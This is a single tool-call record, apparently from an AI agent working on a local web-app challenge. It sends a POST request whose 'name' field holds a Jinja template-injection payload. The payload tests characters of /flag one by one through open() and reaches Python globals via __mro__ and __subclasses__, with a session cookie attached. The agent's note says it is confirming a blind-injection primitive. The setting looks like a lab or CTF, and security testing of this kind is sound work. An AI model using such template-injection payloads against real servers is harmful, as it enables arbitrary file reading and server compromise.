# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 验证字符串比较false分支是否返回302以确认盲注原语可用

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 302表示false分支正常，500表示open()本身被拦截","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","method":"POST","post-params":"name={% if open('/flag').read()[0]=='z' %}{{''.__class__.__mro__[1].__subclasses__()[0].__init__.__globals__}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"human_readable_thought":"验证字符串比较false分支是否返回302以确认盲注原语可用","identifier":"test_false_branch_string_compare","next_movements":[{"id":"string_compare_blind","op":"doing"}]}
```

